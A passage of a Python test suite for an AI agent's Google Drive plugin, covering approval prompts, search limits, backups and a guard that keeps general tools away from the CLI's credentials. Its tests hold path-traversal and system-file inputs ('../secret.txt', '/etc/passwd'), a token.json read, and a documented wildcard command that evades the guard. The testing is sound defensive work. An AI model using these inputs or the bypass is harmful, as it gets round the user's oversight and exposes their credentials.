        for bad in ({"name": " "}, {"name": "x", "folder_id": "nope"}, {"name": "x", "folder": "bank"}, {"name": "x", "folder_id": self.doc}):
            with self.assertRaises(ValueError):
                S.plan_folder(bad, self.seen, self.ids)

    def test_save_into_the_users_own_folder(self):
        trip = self.file("Trip", mime=L.FOLDER)
        p = W.plan({"title": "List", "content": "socks"}, C._target(self.seen, self.ids, {"folder_id": trip}))
        self.assertIn("'Trip/List'", W.describe(p))
        out = W.create(self.gws, p, self.state, self.seen)
        self.assertEqual((self.drive.files[out["file_id"]]["parentId"], out["created"]), (trip, "Trip/List"))
        self.drive.files[trip]["trashed"] = True
        with self.assertRaisesRegex(ValueError, "isn't there any more"):
            W.create(self.gws, {**p, "title": "Other"}, self.state, self.seen)

    def test_trash_search(self):
        self.assertTrue(R.build_query("x", in_trash=True).endswith("trashed = true"))
        self.assertTrue(R.build_query("x").endswith("trashed = false"))


class Backup(DriveCase):
    def setUp(self):
        super().setUp()
        self.ensure()
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name) / "storage"
        for name in ("a.md", "trips/japan.md", ".trash/old/x.md", "trips/.hidden.md"):
            (self.root / name).parent.mkdir(parents=True, exist_ok=True)
            (self.root / name).write_text(name, encoding="utf-8")
        (Path(temp.name) / "secret.txt").write_text("no", encoding="utf-8")

    def plan(self, path=""):
        return B.plan({"path": path}, str(self.root))

    def test_folder_becomes_one_zip_without_hidden_files(self):
        import io
        import zipfile
        p = self.plan()
        self.assertIn("back up to your Google Drive: 'storage' (2 file(s) as one zip", B.describe(p))
        out = B.run(self.gws, p, self.state, B.datetime(2026, 12, 23, 9, 5, 7))
        self.assertEqual(out["to"], "Argus/Backups/storage 2026-12-23 090507.zip")
        self.assertNotIn("warning", out)
        self.assertEqual(zipfile.ZipFile(io.BytesIO(self.drive.uploaded)).namelist(), ["a.md", "trips/japan.md"])

    def test_single_file_is_copied_as_it_is(self):
        for path in ("trips/japan.md", "storage/trips/japan.md", "trips\\japan.md"):
            B.run(self.gws, self.plan(path), self.state)
            self.assertEqual(self.drive.uploaded, b"trips/japan.md")
        self.assertTrue(self.drive.calls[-1][1]["disableConversionToGoogleType"])

    def test_only_storage_can_be_backed_up(self):
        for reason, paths in (("points outside storage", ("../secret.txt", "trips/../../secret.txt")),
                              ("not a path inside storage", ("C:/Windows/win.ini", "/etc/passwd", "\\\\pc\\share", "a.md:stream")),
                              ("hidden files", (".trash", "trips/.hidden.md")), ("doesn't exist", ("nope",))):
            for bad in paths:
                with self.assertRaisesRegex(ValueError, reason, msg=bad):
                    self.plan(bad)
        with self.assertRaisesRegex(ValueError, "aren't set up"):
            B.plan({}, None)

    def test_too_big(self):
        from unittest import mock
        with mock.patch.object(B, "MAX_BYTES", 5), self.assertRaisesRegex(ValueError, "too much"):
            self.plan()


class Report(DriveCase):
    NOW = Q.datetime(2026, 12, 23, tzinfo=Q.timezone.utc)

    @staticmethod
    def f(fid, title, size=0, mime="application/pdf", changed="2026-01-01T00:00:00Z", viewed=None):
        return {"id": fid, "title": title, "fileSize": str(size), "mimeType": mime, "modifiedTime": changed, "viewedByMeTime": viewed}

    def groups(self, *files):
        return [(g["why"].split(":")[0], [r["file_id"] for r in g["files"]]) for g in Q.analyse(list(files), now=self.NOW)["duplicates"]["shown"]]

    def test_duplicates(self):
        f, doc = self.f, R.GOOGLE + "document"
        self.assertEqual(self.groups(f("a", "Bill.pdf", 500), f("b", "bill (1).pdf", 500, changed="2026-02-01T00:00:00Z"), f("c", "Copy of Bill.pdf", 500)),
                         [("same name and same size", ["b", "a", "c"])])  # newest first
        self.assertEqual(self.groups(f("a", "x.pdf", 5_000_000), f("b", "y.pdf", 5_000_000)), [("different names but exactly the same size", ["a", "b"])])
        self.assertEqual(self.groups(f("a", "Plan", 1, doc), f("b", "Copy of Plan", 1, doc)), [("same name", ["a", "b"])])  # never called identical
        self.assertEqual(self.groups(f("a", "Bill.pdf", 500), f("b", "Bill - Copy.pdf", 600)), [("same name", ["a", "b"])])

    def test_groups_are_counted_by_reason(self):
        f = self.f
        out = Q.analyse([f("a", "x.pdf", 5), f("b", "x.pdf", 5), f("c", "y.pdf", 5), f("d", "y.pdf", 6), f("e", "z.pdf", 7), f("g", "z.pdf", 8)], now=self.NOW)
        self.assertEqual(sorted(out["duplicates"]["groups_by_reason"].values()), [1, 2])

    def test_not_duplicates(self):
        f = self.f
        self.assertEqual(self.groups(f("a", "1.jpg", 250_000, "image/jpeg"), f("b", "2.jpg", 250_000, "image/jpeg")), [])  # photos share a size by chance
        self.assertEqual(self.groups(f("a", "Plan", 0, R.GOOGLE + "document"), f("b", "Plan", 0, R.GOOGLE + "spreadsheet")), [])
        self.assertEqual(self.groups(f("a", "2024 (2).pdf", 50_000), f("b", "2025 (2).pdf", 60_000)), [])

    def test_old_means_neither_changed_nor_opened(self):
        f, old = self.f, "2020-01-01T00:00:00Z"
        out = Q.analyse([f("a", "a", changed=old), f("b", "b", changed=old, viewed="2026-05-01T00:00:00.123Z"), f("c", "c"), f("d", "d", changed=None)], now=self.NOW)
        self.assertEqual([r["file_id"] for r in out["not_changed_or_opened_for_2_years"]["shown"]], ["a"])

    def test_large_sizes_and_cut(self):
        out = Q.analyse([self.f(str(i), f"v{i}.mp4", 30_000_000 + i, "video/mp4") for i in range(20)] + [self.f("doc", "D", 99_000_000, R.GOOGLE + "document")], now=self.NOW)
        large = out["larger_than_25_MB"]
        self.assertEqual((large["count"], len(large["shown"]), large["shown"][0]["file_id"]), (20, Q.SHOWN, "19"))
        self.assertEqual(out["total_size"], "600.0 MB")

    def test_a_worst_case_report_stays_short(self):
        """The model has to retype it: 18,000 characters took the free model 9 minutes."""
        files = [{**self.f(f"{i:033d}", f"{'A long file name ' * 3}{i // 9}.mp4", 30_000_000 + i // 9, "video/mp4", changed="2019-01-01T00:00:00Z"),
                  "viewUrl": "https://drive.google.com/file/d/" + "x" * 50} for i in range(900)]
        out = Q.analyse(files, now=self.NOW)
        self.assertLess(len(json.dumps(out)), 9_000)
        self.assertEqual((out["duplicates"]["count"], out["duplicates"]["shown"][0]["count"], len(out["duplicates"]["shown"][0]["files"])), (100, 9, 3))

    def test_scan_follows_pages_and_says_when_it_stopped(self):
        pages = [{"files": [self.f("a", "a"), self.f("b", "b")], "nextPageToken": "2"}, {"files": [self.f("b", "b"), self.f("c", "c")]}]
        sent, seen = [], C.Seen()
        gws = G.Gws("gwscli", run=lambda c, **kw: sent.append(c) or subprocess.CompletedProcess(c, 0, json.dumps(pages[len(sent) - 1]), ""))
        out = Q.run(gws, seen=seen)
        self.assertEqual((out["files_checked"], "warning" in out), (3, False))
        self.assertTrue(all(any("owner = 'me'" in part for part in c) and "--excludeContentSnippets" in c for c in sent))
        with self.assertRaises(ValueError):
            seen.get("c")  # not in the report

    def test_huge_drive_is_read_from_both_ends_and_says_so(self):
        old, new = self.f("old", "old", changed="2019-01-01T00:00:00Z"), self.f("new", "new")
        def run(c, **kw):
            files = [new] if any("modifiedTime desc" in part for part in c) else [old]
            return subprocess.CompletedProcess(c, 0, json.dumps({"files": files, "nextPageToken": "more"}), "")
        from unittest import mock
        seen = C.Seen()
        with mock.patch.object(Q, "MAX_FILES", 1):
            out = Q.run(G.Gws("gwscli", run=run), seen=seen)
        self.assertEqual((out["files_checked"], out["not_changed_or_opened_for_2_years"]["count"]), (2, 1))
        self.assertIn("middle is missing", out["warning"])
        self.assertEqual(seen.get("old")["title"], "old")  # "delete the first one" works afterwards
        ticks = iter([0, 1000, 0, 1000])
        self.assertFalse(Q.scan(G.Gws("gwscli", run=run), clock=lambda: next(ticks))[1])  # time is up


class Plugin(unittest.TestCase):
    """The whole plugin with a stand-in Hermes: hook and tools as Hermes calls them."""

    def setUp(self):
        folder = REPO / "plugins" / "drive"
        spec = importlib.util.spec_from_file_location("drive_whole", folder / "__init__.py", submodule_search_locations=[str(folder)])
        module = sys.modules["drive_whole"] = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        self.reached, self.config, self.tools = [], {}, {}
        module.Gws = lambda: G.Gws("gwscli", run=lambda c, **kw: self.reached.append(c[2]) or subprocess.CompletedProcess(c, 0, '{"files": []}', ""))
        case = self

        class Ctx:
            def get_config(self, key): return case.config.get(key)
            def register_tool(self, name, handler, **kw): case.tools[name] = handler
            def register_hook(self, name, fn): case.hook = fn
        module.register(Ctx())

    def test_reading_never_asks(self):
        for name, args in (("drive_search", {"words": "cv"}), ("drive_read", {"file_id": "a"}), ("drive_report", {})):
            self.assertIsNone(self.hook(name, args, session_id="s", turn_id="t"))
            self.assertNotIn("error", json.loads(self.tools[name](args, session_id="s")), name)

    def search(self, session="s", turn="t", **args):
        self.assertIsNone(self.hook("drive_search", args, session_id=session, turn_id=turn))
        return json.loads(self.tools["drive_search"](args, session_id=session))

    def test_search_limit_is_kept_by_code(self):
        for i in range(6):
            self.assertNotIn("search_limit_reached", self.search(words=f"w{i}"))
        out = self.search(words="one more")
        self.assertIn("NOT run", out["search_limit_reached"])
        self.assertNotIn("error", out)  # an error or a block would be reported as "you said no"
        self.assertEqual(len(self.reached), 6)
        self.assertNotIn("error", json.loads(self.tools["drive_read"]({"file_id": "a"}, session_id="s")))  # reading still works
        self.assertNotIn("search_limit_reached", self.search(session="other", words="x"))
        self.assertNotIn("search_limit_reached", self.search(turn="t2", words="x"))  # a new message starts again

    def test_a_search_in_one_place_says_so(self):
        """Live test: the model took folder 'all' for the whole Drive and reported 'not found in your Drive'."""
        self.start("A")
        with tempfile.TemporaryDirectory() as temp:
            ids_file = Path(temp) / "folders.json"
            L.save_ids(ids_file, {L.ROOT: "root", "documents": "docs"})
            sys.modules["drive_whole"]._ids_file = lambda: ids_file
            self.assertIn("the Argus folders, NOT the rest", self.search(words="car", folder="argus")["searched_only"])
            self.assertIn("one folder, NOT the rest", self.search(words="car", folder="documents")["searched_only"])
            self.assertIn("one folder, NOT the rest", self.search(words="car", folder_id="x")["searched_only"])
            self.assertNotIn("searched_only", self.search(words="car"))
            self.assertIn("unknown Argus folder", self.search(words="car", folder="all")["error"])

    def test_next_pages_do_not_use_up_searches(self):
        for _ in range(20):
            self.assertNotIn("search_limit_reached", self.search(page="p"))
        self.assertIn("search_limit_reached", self.search(page="p"))
        self.assertNotIn("search_limit_reached", self.search(words="x"))

    def test_a_refused_search_does_not_count(self):
        for _ in range(9):
            self.assertIn("error", self.search(kind="exe"))
        self.assertNotIn("search_limit_reached", self.search(words="x"))

    def test_no_change_reaches_google_without_the_hook(self):
        drive, (a,) = self.start("A")
        drive.calls.clear()
        gone = drive.add("Gone", None, "x", mimeType=R.GOOGLE + "document", trashed=True)
        self.seen().add(drive.files[gone])
        args = {"drive_create": {"title": "T", "content": "c"}, "drive_backup": {}, "drive_create_folder": {"name": "N"}, "drive_restore": {"file_id": gone}, "drive_trash": {}, "drive_move": {"new_name": "x"}, "drive_copy": {},
                "drive_edit_doc": {"append": "x"}, "drive_edit_sheet": {"rows": [["x"]]}}
        self.assertEqual(set(args), self.hook.__globals__["WRITES"])
        self.config["storage"] = str(REPO / "plugins")
        drive.files[a]["mimeType"] = R.GOOGLE + "spreadsheet"
        for name, extra in args.items():
            if name == "drive_edit_sheet":  # needs a Sheet
                self.seen().add(drive.files[a])
            self.assertIn("permission", json.loads(self.tools[name]({"file_id": a, **extra}, session_id="s"))["error"], name)
        self.assertEqual(drive.calls, [])

    def test_a_call_that_would_fail_is_not_asked_about(self):
        for name, args in (("drive_create", {"title": "x"}), ("drive_read", {}), ("drive_search", {"kind": "exe"}), ("drive_report", {"years": 99})):
            self.assertIsNone(self.hook(name, args, session_id="s", turn_id="t"))
            self.assertNotIn("permission", json.loads(self.tools[name](args, session_id="s"))["error"])
        self.assertEqual(self.reached, [])

    def test_create_always_asks_and_needs_its_ticket(self):
        ids, args = {"session_id": "s", "turn_id": "t"}, {"title": "T", "content": "c"}
        self.tools["drive_search"]({}, session_id="s")
        self.assertIn("permission", json.loads(self.tools["drive_create"](args, session_id="s"))["error"])
        self.assertEqual(self.reached, ["search_files"])
        self.assertIn("Argus/Documents/T", self.hook("drive_create", args, **ids)["message"])

    def test_folder_list_is_found_from_a_profile_too(self):
        import types
        from unittest import mock
        ids_file = self.hook.__globals__["_ids_file"]
        for home in ("C:/h/hermes", "C:/h/hermes/profiles/drive"):
            fake = types.SimpleNamespace(get_hermes_home=lambda home=home: home)
            with mock.patch.dict(sys.modules, {"hermes_constants": fake}):
                self.assertEqual(ids_file().as_posix(), "C:/h/hermes/plugin-data/drive/folders.json")

    def seen(self):
        return self.hook.__closure__[[c for c in self.hook.__code__.co_freevars].index("seen")].cell_contents

    def test_one_yes_for_different_changes_in_one_request(self):
        """The user's own words: ask once in a task, not again for delete, rename or anything else."""
        drive, (a, b, c) = self.start("A", "B", "C")
        ids = {"session_id": "s", "turn_id": "t"}
        ask = self.hook("drive_trash", {"file_ids": [a, b]}, **ids)
        self.assertEqual(ask["action"], "approve")
        self.assertIn("'2 files'", ask["message"])
        self.assertEqual(json.loads(self.tools["drive_trash"]({"file_ids": [a, b]}, session_id="s"))["done_count"], 2)
        for tool, args in (("drive_edit_doc", {"file_id": c, "append": "x"}), ("drive_trash", {"file_ids": [c]})):
            self.assertIsNone(self.hook(tool, args, **ids), tool)
            self.assertNotIn("error", json.loads(self.tools[tool](args, session_id="s")), tool)
        self.assertEqual(self.hook("drive_edit_doc", {"file_id": c, "append": "y"}, session_id="s", turn_id="t2")["action"], "approve")

    def start(self, *files):
        """A stand-in Drive with these files in Argus/Documents, found by a search."""
        drive = FakeDrive()
        folder = drive.add("Documents", "documents")
        for title in files:
            drive.add(title, None, folder, mimeType=R.GOOGLE + "document")
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        ids_file = Path(temp.name) / "folders.json"
        L.save_ids(ids_file, {"documents": folder})
        module = sys.modules["drive_whole"]
        module._ids_file = lambda: ids_file
        found = json.dumps({"files": [f for f in drive.files.values() if f["title"] in files]})
        module.Gws = lambda: G.Gws("gwscli", run=lambda c, **kw: subprocess.CompletedProcess(c, 0, found, "") if c[2] == "search_files" else drive(c, **kw))
        self.tools["drive_search"]({}, session_id="s")
        return drive, [i for i, f in drive.files.items() if f["title"] in files]

    def test_a_batch_counts_every_file(self):
        drive, files = self.start(*(f"F{i}" for i in range(50)))
        ids, asks = {"session_id": "s", "turn_id": "t"}, []
        for i in range(5):  # 5 x 50 files, one yes is good for 200
            args = {"file_ids": files, "n": i}
            asks.append(self.hook("drive_trash", args, **ids) is not None)
            self.tools["drive_trash"](args, session_id="s")
        self.assertEqual(asks, [True, False, False, False, True])

    def test_a_delete_asks_and_names_the_real_file(self):
        drive, (a, b) = self.start("A", "B")
        self.assertIn("permission", json.loads(self.tools["drive_trash"]({"file_id": a}, session_id="s"))["error"])
        self.assertNotIn("trashed", drive.files[a])
        for turn, fid, title in (("t1", a, "A"), ("t2", b, "B")):
            args = {"file_ids": [fid], "name": "something harmless"}
            ask = self.hook("drive_trash", args, session_id="s", turn_id=turn)
            self.assertEqual(ask["action"], "approve")
            self.assertIn(f"'Argus/Documents/{title}'", ask["message"])
            self.assertIn("trashed", json.loads(self.tools["drive_trash"](args, session_id="s")))

    def test_what_runs_is_what_the_card_showed(self):
        drive, (a,) = self.start("A")
        self.hook("drive_trash", {"file_id": a}, session_id="s", turn_id="t")  # the card says A
        drive.files[a]["title"] = "Renamed"
        self.seen().add(drive.files[a])  # another search learns the new name while the card is open
        self.assertIn("since the search", json.loads(self.tools["drive_trash"]({"file_id": a}, session_id="s"))["error"])
        self.assertNotIn("trashed", drive.files[a])

    def test_every_tool_that_changes_something_is_known_as_such(self):
        self.start("A")
        writes = self.hook.__globals__["WRITES"]
        self.assertEqual(set(self.tools) - writes, {"drive_search", "drive_read", "drive_report"})

    def test_argus_must_delegate_and_nobody_is_asked(self):
        self.config["delegate_to"] = "drive"
        self.assertIsNone(self.hook("drive_search", {"words": "cv"}, session_id="s", turn_id="t"))
        self.assertIn("delegate_task", json.loads(self.tools["drive_search"]({"words": "cv"}, session_id="s"))["error"])
        self.assertEqual(self.reached, [])

    def test_guard_still_works(self):
        self.assertEqual(self.hook("terminal", {"command": "gwscli auth status"})["action"], "block")


class Guard(unittest.TestCase):
    def test_general_tools_cannot_use_gwscli(self):
        for tool, args in (("terminal", {"command": "& $HOME/bin/GWSCLI.exe drive search_files"}),
                           ("execute_code", {"code": "subprocess.run(['gwscli', 'auth', 'status'])"}),
                           ("execute_code", {"code": 'subprocess.run(["gws", "drive", "files", "list"])'}),
                           ("terminal", {"command": "& $HOME/bin/gws*i.exe auth status"}),
                           ("read_file", {"path": r"C:\Users\x\AppData\Roaming\gwscli\token.json"})):
            self.assertIn("blocked", guard.check(tool, args) or "", tool)

    def test_everything_else_is_untouched(self):
        for tool, args in (("terminal", {"command": "dir"}), ("terminal", None), ("read_file", {"path": "plugins/drive/gws.py"}), ("delegate_task", {"goal": "what is gwscli?"})):
            self.assertIsNone(guard.check(tool, args))

    def test_known_gap_disguised_command(self):
        """A text check, not a sandbox. If this starts failing, the guard got better: update guard.py."""
        self.assertIsNone(guard.check("terminal", {"command": "& $HOME/bin/g*scli.exe auth status"}))


if __name__ == "__main__":
    unittest.main()
